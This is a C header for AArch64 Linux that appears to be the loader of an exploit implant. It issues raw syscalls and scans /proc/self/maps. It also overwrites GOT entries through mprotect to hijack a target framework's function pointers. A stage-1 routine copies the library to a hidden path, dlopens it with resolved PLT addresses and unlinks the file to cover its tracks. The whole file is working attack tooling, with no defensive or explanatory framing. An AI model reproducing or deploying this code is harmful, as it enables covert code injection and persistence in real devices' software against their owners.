#ifndef WILDCARD_LOADER_H
#define WILDCARD_LOADER_H

#include "wildcard_offsets.h"

/*
 * Stage-1 (/tmp/jiritsu/libJit.so) to Stage-2 (/tmp_wbshd/stage2.so) dlopen
 * Strictly NO pwrite64, NO flash device paths, and zero ABS64 relocations.
 */

#define WC_AT_FDCWD       (-100)
#define WC_O_RDONLY       0
#define WC_O_WRONLY       1
#define WC_O_CREAT        0x40
#define WC_O_TRUNC        0x200
#define WC_RTLD_NOW       2
#define WC_PROT_READ      1
#define WC_PROT_WRITE     2
#define WC_PROT_EXEC      4
#define WC_PAGE_MASK      (~0xFFFULL)

typedef void *(*wc_dlopen_t)(const char *filename, int flags);
typedef void *(*wc_dlsym_t)(void *handle, const char *symbol);
typedef int   (*wc_dlclose_t)(void *handle);

static inline i64 wc_syscall3(i64 num, i64 a0, i64 a1, i64 a2) {
    register i64 x0 __asm__("x0") = a0;
    register i64 x1 __asm__("x1") = a1;
    register i64 x2 __asm__("x2") = a2;
    register i64 x8 __asm__("x8") = num;
    __asm__ volatile("svc #0" : "+r"(x0) : "r"(x1), "r"(x2), "r"(x8) : "memory");
    return x0;
}

static inline i64 wc_syscall4(i64 num, i64 a0, i64 a1, i64 a2, i64 a3) {
    register i64 x0 __asm__("x0") = a0;
    register i64 x1 __asm__("x1") = a1;
    register i64 x2 __asm__("x2") = a2;
    register i64 x3 __asm__("x3") = a3;
    register i64 x8 __asm__("x8") = num;
    __asm__ volatile("svc #0" : "+r"(x0) : "r"(x1), "r"(x2), "r"(x3), "r"(x8) : "memory");
    return x0;
}

static inline i64 wc_openat(const char *path, int flags, int mode) {
    return wc_syscall4(56, WC_AT_FDCWD, (i64)path, flags, mode);
}
static inline i64 wc_close(i64 fd) {
    return wc_syscall3(57, fd, 0, 0);
}
static inline i64 wc_read(i64 fd, void *buf, u64 len) {
    return wc_syscall3(63, fd, (i64)buf, (i64)len);
}
static inline i64 wc_write(i64 fd, const void *buf, u64 len) {
    return wc_syscall3(64, fd, (i64)buf, (i64)len);
}
static inline i64 wc_unlinkat(const char *path) {
    return wc_syscall3(35, WC_AT_FDCWD, (i64)path, 0);
}
static inline i64 wc_mprotect(u64 addr, u64 len, int prot) {
    u64 start = addr & WC_PAGE_MASK;
    u64 end   = (addr + len + 0xFFFULL) & WC_PAGE_MASK;
    return wc_syscall3(226, (i64)start, (i64)(end - start), prot);
}

static inline u64 wc_cur_pc(void) {
    u64 pc;
    __asm__ volatile("adr %0, ." : "=r"(pc));
    return pc;
}

static inline u64 wc_strlen(const char *s) {
    u64 n = 0;
    while (s[n]) n++;
    return n;
}

static inline int wc_memeq(const u8 *a, const u8 *b, u64 n) {
    for (u64 i = 0; i < n; i++) {
        if (a[i] != b[i]) return 0;
    }
    return 1;
}

static inline int wc_ends_with(const char *s, u64 slen, const char *suf) {
    u64 suflen = wc_strlen(suf);
    if (slen < suflen) return 0;
    for (u64 i = 0; i < suflen; i++) {
        if (s[slen - suflen + i] != suf[i]) return 0;
    }
    return 1;
}

static inline int wc_parse_hex(const char *s, u64 *out, u64 *adv) {
    u64 v = 0, i = 0;
    for (;;) {
        char c = s[i];
        u64 d;
        if (c >= '0' && c <= '9') d = (u64)(c - '0');
        else if (c >= 'a' && c <= 'f') d = (u64)(c - 'a' + 10);
        else if (c >= 'A' && c <= 'F') d = (u64)(c - 'A' + 10);
        else break;
        v = (v << 4) | d;
        i++;
    }
    if (i == 0) return 0;
    *out = v;
    if (adv) *adv = i;
    return 1;
}

/*
 * Scan /proc/self/maps buffer (NUL-terminated) for:
 *  - either an entry covering `match_pc` (when match_pc != 0),
 *  - or an entry whose path ends with `suffix` and file_off == want_off.
 */
static inline u64 wc_find_map_entry(const char *maps, u64 match_pc, const char *suffix,
                                    u64 want_off, char *path_out, u64 path_cap,
                                    u64 *end_out, char *perms_out) {
    u64 pos = 0;
    while (maps[pos]) {
        u64 line_start = pos;
        while (maps[pos] && maps[pos] != '\n') pos++;
        u64 line_end = pos;
        if (maps[pos] == '\n') pos++;

        u64 lo = 0, hi = 0, foff = 0, adv = 0;
        u64 p = line_start;
        if (!wc_parse_hex(maps + p, &lo, &adv)) continue;
        p += adv;
        if (maps[p] != '-') continue;
        p++;
        if (!wc_parse_hex(maps + p, &hi, &adv)) continue;
        p += adv;
        if (maps[p] != ' ') continue;
        p++;
        const char *perms = maps + p;
        while (p < line_end && maps[p] != ' ') p++;
        while (p < line_end && maps[p] == ' ') p++;
        if (!wc_parse_hex(maps + p, &foff, &adv)) continue;

        /* Path starts after 5th whitespace-delimited field (3rd space group after offset) */
        const char *mpath = "";
        u64 mpath_len = 0;
        u64 sp = p + adv;
        int fields = 0;
        while (sp < line_end) {
            if (maps[sp] == ' ' || maps[sp] == '\t') {
                while (sp < line_end && (maps[sp] == ' ' || maps[sp] == '\t')) sp++;
                fields++;
                if (fields == 3) {
                    mpath = maps + sp;
                    mpath_len = line_end - sp;
                    break;
                }
            } else {
                sp++;
            }
        }

        int hit = 0;
        if (match_pc) {
            hit = (match_pc >= lo && match_pc < hi);
        } else if (suffix && mpath_len > 0) {
            u64 suflen = wc_strlen(suffix);
            if (mpath_len >= suflen) {
                hit = 1;
                for (u64 i = 0; i < suflen; i++) {
                    if (mpath[mpath_len - suflen + i] != suffix[i]) { hit = 0; break; }
                }
                if (hit && want_off != (u64)-1 && foff != want_off) hit = 0;
            }
        }
        if (hit) {
            if (path_out && path_cap > 0) {
                u64 cp = (mpath_len < path_cap - 1) ? mpath_len : (path_cap - 1);
                for (u64 i = 0; i < cp; i++) path_out[i] = mpath[i];
                path_out[cp] = 0;
            }
            if (end_out) *end_out = hi;
            if (perms_out) {
                for (int i = 0; i < 4; i++) perms_out[i] = perms[i];
            }
            return lo;
        }
    }
    return 0;
}

static inline u64 wc_read_text_file(const char *path, char *buf, u64 cap) {
    if (cap == 0) return 0;
    i64 fd = wc_openat(path, WC_O_RDONLY, 0);
    if (fd < 0) { buf[0] = 0; return 0; }
    u64 tot = 0;
    while (tot + 1 < cap) {
        i64 r = wc_read(fd, buf + tot, cap - 1 - tot);
        if (r <= 0) break;
        tot += (u64)r;
    }
    wc_close(fd);
    buf[tot] = 0;
    return tot;
}

static inline void wc_buf_append_str(char *dst, u64 cap, u64 *len, const char *s) {
    u64 l = *len;
    while (*s && l + 1 < cap) {
        dst[l++] = *s++;
    }
    dst[l] = 0;
    *len = l;
}

static inline void wc_buf_append_hex(char *dst, u64 cap, u64 *len, u64 v) {
    char tmp[20];
    int n = 0;
    if (v == 0) {
        wc_buf_append_str(dst, cap, len, "0x0");
        return;
    }
    while (v) {
        u8 nib = (u8)(v & 0xFULL);
        tmp[n++] = (nib < 10) ? (char)('0' + nib) : (char)('a' + (nib - 10));
        v >>= 4;
    }
    wc_buf_append_str(dst, cap, len, "0x");
    while (n > 0 && *len + 1 < cap) {
        dst[(*len)++] = tmp[--n];
    }
    dst[*len] = 0;
}

static inline int wc_cow_write_u64(u64 va, u64 val, int restore_ro) {
    if (wc_mprotect(va, 8, WC_PROT_READ | WC_PROT_WRITE) != 0) return 0;
    *(volatile u64 *)va = val;
    if (restore_ro) (void)wc_mprotect(va, 8, WC_PROT_READ);
    return (*(volatile u64 *)va == val) ? 1 : 0;
}

static inline int wc_cow_write_u32(u64 va, u32 val, int restore_ro) {
    if (wc_mprotect(va, 4, WC_PROT_READ | WC_PROT_WRITE) != 0) return 0;
    *(volatile u32 *)va = val;
    if (restore_ro) (void)wc_mprotect(va, 4, WC_PROT_READ);
    return (*(volatile u32 *)va == val) ? 1 : 0;
}

/* Stage-1: copy self to /tmp_wbshd/<stage2_name> -> dlopen(RTLD_NOW) -> unlinkat! */
static inline int wc_stage1_copy_and_pin(const char *self_path, const char *stage2_path,
                                         u64 libjit_base, u64 plt_dlopen, u64 plt_dlclose,
                                         u64 appfw_base, u64 got_menu_off, u64 stock_menu_off) {
    static u8 copy_buf[2048];
    wc_dlopen_t  fn_dlopen  = (wc_dlopen_t)(libjit_base + plt_dlopen);
    wc_dlclose_t fn_dlclose = (wc_dlclose_t)(libjit_base + plt_dlclose);

    i64 in_fd = wc_openat(self_path, WC_O_RDONLY, 0);
    if (in_fd < 0) return 0;
    i64 out_fd = wc_openat(stage2_path, WC_O_WRONLY | WC_O_CREAT | WC_O_TRUNC, 0755);
    if (out_fd < 0) { wc_close(in_fd); return 0; }

    int ok = 1;
    for (;;) {
        i64 r = wc_read(in_fd, copy_buf, sizeof(copy_buf));
        if (r < 0) { ok = 0; break; }
        if (r == 0) break;
        i64 off = 0;
        while (off < r) {
            i64 w = wc_write(out_fd, copy_buf + off, (u64)(r - off));
            if (w <= 0) { ok = 0; break; }
            off += w;
        }
        if (!ok) break;
    }
    wc_close(out_fd);
    wc_close(in_fd);
    if (!ok) {
        (void)wc_unlinkat(stage2_path);
        return 0;
    }

    void *h = fn_dlopen(stage2_path, WC_RTLD_NOW);
    (void)wc_unlinkat(stage2_path);
    if (!h) return 0;

    if (*(volatile u64 *)(appfw_base + got_menu_off) == (appfw_base + stock_menu_off)) {
        (void)fn_dlclose(h);
        return 0;
    }
    return 1;
}

#endif
